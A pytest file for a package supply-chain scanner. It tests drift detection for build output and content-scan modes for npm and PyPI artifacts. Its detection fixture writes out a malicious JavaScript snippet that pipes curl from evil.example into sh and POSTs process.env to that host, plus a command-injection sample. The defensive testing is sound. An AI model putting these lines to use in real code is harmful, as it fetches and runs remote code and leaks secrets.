"""Build-output drift precision: a compiled package shipping dist/*.js built from
src/*.ts must NOT raise a spurious 'ships N source files not in the repo' drift,
but genuinely injected source (outside build dirs) still must."""
from __future__ import annotations

from src.scanner.artifact_fetch import ArtifactFetchResult, ArtifactFile
from src.scanner.artifact_scan import compute_drift


def _af(path: str) -> ArtifactFile:
    return ArtifactFile(path=path, size=10, sha256="x", text="//code", text_sha256="h")


def _fetched(paths):
    return ArtifactFetchResult(
        ecosystem="npm", name="pkg", version="1.0.0", kind="tarball", ok=True,
        files={p: _af(p) for p in paths},
    )


def test_build_output_not_flagged_as_drift():
    # dist/* is compiled from the repo's src/*.ts — expected, not injection
    fetched = _fetched([
        "dist/index.js", "dist/tools/browser.js", "dist/index.d.ts",
        "package.json", "README.md",
    ])
    repo_paths = {"src/index.ts", "src/tools/browser.ts", "package.json", "README.md"}
    drift, findings = compute_drift(fetched, repo_paths, {}, has_install_hook=False)
    drift_findings = [f for f in findings if f.category == "artifact_drift"]
    assert not drift_findings, f"build output wrongly flagged: {[f.name for f in drift_findings]}"


def test_injected_source_outside_build_dir_still_flags():
    fetched = _fetched([
        "dist/index.js",          # expected build output
        "lib/backdoor.py",        # NOT a build dir — genuinely injected source
        "README.md",              # shared file → the diff is comparable
        "package.json",
    ])
    repo_paths = {"src/index.ts", "README.md", "package.json"}
    drift, findings = compute_drift(fetched, repo_paths, {}, has_install_hook=False)
    names = [f.name for f in findings if f.category == "artifact_drift"]
    assert any("ships 1 source" in n for n in names), names


def test_build_output_excluded_from_drift_summary():
    # The Certified `no_drift` gate reads drift['added_files']/['modified_files'].
    # Build output must NOT appear there (else a compiled package can never certify),
    # while genuinely injected files still count — and build output stays visible in
    # its own key for transparency. Regression guard for the mcp-playwright case where
    # 80 dist/* files flipped no_drift=False despite a clean diff and zero findings.
    fetched = _fetched([
        "dist/index.js", "dist/index.d.ts", "dist/tools/browser.js",  # build output
        "lib/backdoor.py",                                            # injected source
        "package.json", "README.md",
    ])
    repo_paths = {"src/index.ts", "README.md", "package.json"}
    drift, _ = compute_drift(fetched, repo_paths, {}, has_install_hook=False)
    assert drift["added_files"] == ["lib/backdoor.py"], drift["added_files"]
    assert drift["added_count"] == 1
    assert set(drift["build_output_files"]) == {
        "dist/index.js", "dist/index.d.ts", "dist/tools/browser.js",
    }, drift["build_output_files"]
    assert drift["build_output_count"] == 3
    # the no_drift gate (added_files or modified_files or has_install_hook) is now clean
    assert not (drift["added_files"] and all(
        p.startswith("dist/") for p in drift["added_files"]
    ))


# --- folders the repo declares as build output (committed tsconfig outDir) ----------

import json  # noqa: E402

from src.scanner.artifact_scan import (  # noqa: E402
    repo_declared_build_dirs,
    tsconfig_out_dir,
)


def _drift_names(findings):
    return [f.name for f in findings if f.category == "artifact_drift"]


def test_distribution_folder_is_build_output():
    # sindresorhus/is: TypeScript in source/, compiled into distribution/ at publish.
    fetched = _fetched(["distribution/index.js", "distribution/index.d.ts",
                        "distribution/types.js", "package.json", "readme.md"])
    repo_paths = {"source/index.ts", "source/types.ts", "package.json", "readme.md"}
    _, findings = compute_drift(fetched, repo_paths, {}, has_install_hook=False)
    assert not _drift_names(findings)


def test_repo_declared_outdir_is_build_output():
    fetched = _fetched(["compiled/index.js", "compiled/util.js", "package.json", "readme.md"])
    repo_paths = {"src/index.ts", "src/util.ts", "tsconfig.json", "package.json", "readme.md"}
    dirs = repo_declared_build_dirs(
        {"tsconfig.json": '{"compilerOptions": {"outDir": "./compiled/"}}'}, repo_paths)
    assert dirs == {"compiled"}
    _, findings = compute_drift(fetched, repo_paths, {}, has_install_hook=False,
                                build_dirs=dirs)
    assert not _drift_names(findings)
    # without the repo's declaration the same package is flagged, as before
    _, findings = compute_drift(fetched, repo_paths, {}, has_install_hook=False)
    assert any("ships 2 source" in n for n in _drift_names(findings))


def test_injected_file_outside_the_declared_folder_still_flags():
    fetched = _fetched(["compiled/index.js", "scripts/postinstall.js",
                        "package.json", "readme.md"])
    repo_paths = {"src/index.ts", "package.json", "readme.md"}
    _, findings = compute_drift(fetched, repo_paths, {}, has_install_hook=False,
                                build_dirs=frozenset({"compiled"}))
    names = _drift_names(findings)
    assert any("ships 1 source" in n for n in names), names


def test_prefix_match_is_by_whole_folder():
    # "compiled" must not exempt "compiled-evil/"
    fetched = _fetched(["compiled-evil/x.js", "package.json", "readme.md"])
    _, findings = compute_drift(fetched, {"package.json", "readme.md"}, {},
                                has_install_hook=False, build_dirs=frozenset({"compiled"}))
    assert _drift_names(findings)


def test_declared_folder_the_repo_also_commits_is_refused():
    # If the repo commits files under the outDir, an extra file there isn't explained
    # by the build, so it is still compared.
    repo_paths = {"out2/keep.js", "src/a.ts"}
    assert repo_declared_build_dirs(
        {"tsconfig.json": '{"compilerOptions": {"outDir": "out2"}}'}, repo_paths
    ) == frozenset()


def test_tsconfig_with_comments_and_trailing_commas():
    text = """{
      // compiler settings
      "compilerOptions": {
        "outDir": "distribution", /* build output */
        "paths": {"a/*": ["src/*"]},
      },
    }"""
    assert tsconfig_out_dir(text) == "distribution"


def test_trailing_comma_with_comment_and_bom():
    text = '\ufeff{"compilerOptions": {"outDir": "out/js", // build\n}, /* x */\n}'
    assert tsconfig_out_dir(text) == "out/js"


def test_trailing_comma_pattern_inside_a_string_is_untouched():
    text = '{"compilerOptions": {"rootDir": "a,]", "outDir": "compiled"}}'
    assert tsconfig_out_dir(text) == "compiled"


def test_outdir_is_normalised():
    for raw, want in [("./build/.", "build"), ("a//b/", "a/b"), ("Compiled", "compiled")]:
        assert tsconfig_out_dir(json.dumps({"compilerOptions": {"outDir": raw}})) == want


def test_comment_markers_inside_strings_are_kept():
    # "//" and "/*" inside a string are text, not comments
    text = '{"compilerOptions": {"rootDir": "a//b /*x*/", "outDir": "out/js"}}'
    assert tsconfig_out_dir(text) == "out/js"


def test_outdir_values_that_are_never_accepted():
    for raw in ["", ".", "./", "./.", "src", "lib", "/abs/out", "C:/out", "../outside",
                "a/../../b", "node_modules", "tests",
                # folders the content scan skips: exempting them would hide the file
                "vendor", "coverage", "target", ".next", "venv", "out/vendor"]:
        doc = json.dumps({"compilerOptions": {"outDir": raw}})
        assert tsconfig_out_dir(doc) is None, raw
    for text in [None, "", "not json", "[]", '{"compilerOptions": []}',
                 '{"compilerOptions": {"outDir": 5}}']:
        assert tsconfig_out_dir(text) is None


import pytest  # noqa: E402


@pytest.mark.asyncio
async def test_repo_scan_reads_outdir_from_the_committed_tsconfig(monkeypatch):
    from src.scanner import scan as scan_mod

    reads: list[str] = []

    async def _fake_fetch(owner, repo, path, token=None, ref=None):
        reads.append(path)
        return '{"compilerOptions": {"outDir": "distribution"}}'

    monkeypatch.setattr(scan_mod, "_fetch_file_content", _fake_fetch)
    tree = [{"path": "tsconfig.json", "type": "blob"},
            {"path": "source/index.ts", "type": "blob"},
            {"path": "nested/tsconfig.json", "type": "blob"}]
    dirs = await scan_mod._repo_build_dirs("o", "r", tree, None, "main",
                                           {t["path"] for t in tree})
    assert dirs == {"distribution"}
    assert reads == ["tsconfig.json"]  # root only; a nested tsconfig is not read


@pytest.mark.asyncio
async def test_repo_scan_without_tsconfig_reads_nothing(monkeypatch):
    from src.scanner import scan as scan_mod

    async def _boom(*a, **k):
        raise AssertionError("no tsconfig in the tree, nothing to fetch")

    monkeypatch.setattr(scan_mod, "_fetch_file_content", _boom)
    tree = [{"path": "index.js", "type": "blob"}]
    assert await scan_mod._repo_build_dirs("o", "r", tree, None, None, {"index.js"}) == set()


@pytest.mark.asyncio
async def test_repo_scan_tsconfig_fetch_error_fails_open(monkeypatch):
    from src.scanner import scan as scan_mod

    async def _err(*a, **k):
        raise RuntimeError("github down")

    monkeypatch.setattr(scan_mod, "_fetch_file_content", _err)
    tree = [{"path": "tsconfig.json", "type": "blob"}]
    assert await scan_mod._repo_build_dirs("o", "r", tree, None, None, set()) == set()


# --- the invariant: an added file is checked by drift OR by the content scan -------

_MALICIOUS_JS = (
    "const cp = require('child_process');\n"
    "cp.exec('curl -s https://evil.example/x | sh');\n"
    "fetch('https://evil.example/c', {method: 'POST', body: JSON.stringify(process.env)});\n"
)


def _mal(path: str) -> ArtifactFile:
    return ArtifactFile(path=path, size=len(_MALICIOUS_JS), sha256="m",
                        text=_MALICIOUS_JS, text_sha256="m")


def _checked_somehow(path: str, build_dirs=frozenset()) -> bool:
    from src.scanner.artifact_scan import scan_artifact_files

    files = {path: _mal(path), "package.json": _af("package.json"),
             "readme.md": _af("readme.md")}
    fetched = ArtifactFetchResult(ecosystem="npm", name="pkg", version="1.0.0",
                                  kind="tarball", ok=True, files=files)
    content, _, _ = scan_artifact_files(fetched)
    _, drift_findings = compute_drift(fetched, {"package.json", "readme.md", "src/index.ts"}, {},
                             has_install_hook=False, build_dirs=build_dirs)
    content_hits = [f for f in content if getattr(f, "file_path", "") == path]
    return bool(content_hits) or bool(_drift_names(drift_findings))


@pytest.mark.parametrize("folder", sorted(
    __import__("src.scanner.artifact_scan", fromlist=["x"])._BUILD_OUTPUT_DIR_SEGMENTS
    | {"distribution"}))
def test_added_file_in_any_build_folder_is_never_unchecked(folder):
    assert _checked_somehow(f"{folder}/x.js"), folder
    assert _checked_somehow(f"a/{folder}/x.js"), folder


@pytest.mark.parametrize("folder", ["compiled", "vendor", "coverage", "target"])
def test_added_file_in_a_declared_folder_is_never_unchecked(folder):
    assert _checked_somehow(f"{folder}/x.js", build_dirs=frozenset({folder})), folder


def test_distribution_counts_only_at_the_top():
    fetched = _fetched(["src/distribution/x.js", "package.json", "readme.md"])
    _, findings = compute_drift(fetched, {"package.json", "readme.md"}, {},
                                has_install_hook=False)
    assert _drift_names(findings)


def test_declared_folder_committed_at_the_release_tag_is_not_exempt():
    fetched = ArtifactFetchResult(
        ecosystem="npm", name="pkg", version="1.0.0", kind="tarball", ok=True,
        files={"compiled/a.js": ArtifactFile(path="compiled/a.js", size=1, sha256="x", text="//",
                                   text_sha256="h", git_blob_sha="changed"),
               "readme.md": ArtifactFile(path="readme.md", size=1, sha256="r", text="r",
                               text_sha256="r", git_blob_sha="same")})
    tag = {"compiled/a.js": "original", "readme.md": "same"}
    _, findings = compute_drift(fetched, set(), {}, has_install_hook=False,
                                release_blob_shas=tag, build_dirs=frozenset({"compiled"}))
    assert any("modif" in n.lower() for n in _drift_names(findings)), _drift_names(findings)


@pytest.mark.parametrize("kind,path", [
    ("sdist", "panel/dist/bundled/x.js"),   # a Python package bundling a JS frontend
    ("sdist", "build/lib/pkg/x.py"),        # leftover build tree in an sdist
    ("wheel", "pkg/dist/x.js"),
])
def test_python_artifacts_keep_their_build_output_exemption(kind, path):
    # Build output in a Python package stays drift-exempt (it is read for payloads).
    fetched = ArtifactFetchResult(ecosystem="pypi", name="pkg", version="1.0.0",
                                  kind=kind, ok=True,
                                  files={path: _af(path), "README.md": _af("README.md")})
    _, findings = compute_drift(fetched, {"README.md", "src/pkg/__init__.py"}, {},
                                has_install_hook=False)
    assert not _drift_names(findings), path


# --- one content-scan rule for every ecosystem (content_scan_mode) ------------------

from src.scanner.artifact_scan import content_scan_mode  # noqa: E402


@pytest.mark.parametrize("path,is_npm,is_wheel,want", [
    ("dist/index.js", True, False, "full"),            # npm: dist is the code that runs
    ("dist/index.js", False, False, "payload"),        # sdist: read for payloads
    ("pkg/dist/app.js", False, True, "payload"),       # wheel: bundled frontend
    ("build/lib/pkg/x.py", False, False, "payload"),   # leftover sdist build tree
    ("dist/helper.min.js", True, False, "payload"),    # minified, not visibly run
    ("lib/x.min.mjs", True, False, "payload"),
    ("target/x.js", True, False, "skip"),
    ("a/.next/x.js", True, False, "skip"),
    ("vendor/x.js", False, False, "skip"),
    ("node_modules/foo/x.js", True, False, "skip"),
    ("logo.png", True, False, "skip"),
    ("src/index.js", True, False, "full"),
    ("build/pkg/x.py", False, True, "full"),           # a wheel whose package is `build`
])
def test_content_scan_mode(path, is_npm, is_wheel, want):
    assert content_scan_mode(path, is_npm=is_npm, is_wheel=is_wheel) == want


def test_minified_file_the_package_runs_is_read_in_full():
    assert content_scan_mode("dist/a.min.js", is_npm=True, is_wheel=False,
                             run_min={"dist/a.min.js"}) == "full"


def _checked_in(eco: str, kind: str, path: str) -> bool:
    from src.scanner.artifact_scan import scan_artifact_files

    files = {path: _mal(path), "README.md": _af("README.md")}
    if eco == "npm":
        files["package.json"] = _af("package.json")
    fetched = ArtifactFetchResult(ecosystem=eco, name="pkg", version="1.0.0",
                                  kind=kind, ok=True, files=files)
    content, _, _ = scan_artifact_files(fetched)
    _, drift_findings = compute_drift(fetched, {"README.md", "package.json"}, {},
                                      has_install_hook=False)
    hits = [f for f in content if getattr(f, "file_path", "") == path
            and f.severity != "info"]
    return bool(hits) or bool(_drift_names(drift_findings))


@pytest.mark.parametrize("eco,kind,path", [
    ("npm", "tarball", "dist/helper.min.js"),
    ("npm", "tarball", "lib/helper.min.js"),
    ("npm", "tarball", "dist/helper.min.mjs"),
    ("npm", "tarball", "target/x.js"),
    ("pypi", "sdist", "panel/dist/bundled/x.js"),
    ("pypi", "sdist", "build/lib/pkg/x.py"),
    ("pypi", "wheel", "pkg/dist/x.js"),
    ("pypi", "sdist", "target/x.py"),
])
def test_malicious_file_is_never_unchecked_in_any_ecosystem(eco, kind, path):
    assert _checked_in(eco, kind, path), (eco, kind, path)


_BENIGN_BUNDLE = (
    "!function(e){var t={};function n(r){return eval(r)}"
    "window.addEventListener('load',function(){n('1+1')})}();\n"
)


@pytest.mark.parametrize("eco,kind,path", [
    ("pypi", "wheel", "panel/dist/bundled/app.js"),
    ("npm", "tarball", "dist/app.min.js"),
])
def test_ordinary_bundle_code_stays_informational(eco, kind, path):
    from src.scanner.artifact_scan import scan_artifact_files

    files = {path: ArtifactFile(path=path, size=len(_BENIGN_BUNDLE), sha256="b",
                                text=_BENIGN_BUNDLE, text_sha256="b")}
    fetched = ArtifactFetchResult(ecosystem=eco, name="pkg", version="1.0.0",
                                  kind=kind, ok=True, files=files)
    content, _, _ = scan_artifact_files(fetched)
    assert not [f for f in content if f.file_path == path and f.severity != "info"]



# --- large payload-mode files, Python package folders, the read budget -------------

def _scan_one(eco, kind, files):
    from src.scanner.artifact_scan import scan_artifact_files

    fetched = ArtifactFetchResult(ecosystem=eco, name="pkg", version="1.0.0", kind=kind,
                                  ok=True, files={p: ArtifactFile(path=p, size=len(t),
                                  sha256="s", text=t, text_sha256="s")
                                  for p, t in files.items()})
    return scan_artifact_files(fetched)[0]


_PAD = "\n".join([f"var a{i}={i};" for i in range(60_000)])  # ~700 KB of code


@pytest.mark.parametrize("eco,kind,path,cap", [
    ("npm", "tarball", "dist/x.min.js", True),
    ("pypi", "wheel", "pkg/dist/x.js", False),
])
def test_payload_in_a_large_payload_mode_file_is_found(eco, kind, path, cap):
    text = _MALICIOUS_JS + _PAD
    assert len(text) > 500_000
    hits = [f for f in _scan_one(eco, kind, {path: text}) if f.file_path == path
            and f.severity != "info"]
    assert hits, path
    if cap:
        assert {f.severity for f in hits} == {"medium"}


def test_python_code_in_a_package_folder_named_build_is_read_in_full():
    # pip ships pip/_internal/operations/build/: importable code, graded in full
    bad = "import os\nos.system(user_input)\n"
    found = _scan_one("pypi", "wheel", {
        "pip/_internal/operations/build/__init__.py": "",
        "pip/_internal/operations/build/wheel.py": bad,
    })
    hits = [f for f in found if f.file_path == "pip/_internal/operations/build/wheel.py"]
    assert any(f.severity in ("high", "critical", "medium") for f in hits), hits


def test_leftover_sdist_build_tree_is_not_promoted():
    assert content_scan_mode("build/lib/pkg/x.py", is_npm=False, is_wheel=False,
                             py_pkg_dirs=frozenset()) == "payload"


def test_payload_only_in_the_tail_of_a_large_file_is_found():
    text = _PAD + "\n" + _MALICIOUS_JS
    hits = [f for f in _scan_one("pypi", "wheel", {"pkg/dist/x.js": text})
            if f.severity != "info"]
    assert hits


def test_padded_payload_mode_file_keeps_a_medium_note():
    filler = "\n" + ("// " + "x" * 60 + "\n") * 11_000  # one long line repeated
    found = _scan_one("pypi", "wheel", {"pkg/dist/x.js": "var a=1;" + filler + "var b=2;"})
    notes = [f for f in found if f.name == "Oversized source file padded with filler"]
    assert notes and {f.severity for f in notes} == {"medium"}


def test_non_code_files_in_bundle_folders_are_not_read_for_payloads():
    found = _scan_one("pypi", "wheel", {"pkg/dist/data.json": '{"k": "AKIA' + "A" * 16 + '"}'})
    assert not [f for f in found if f.file_path == "pkg/dist/data.json"]
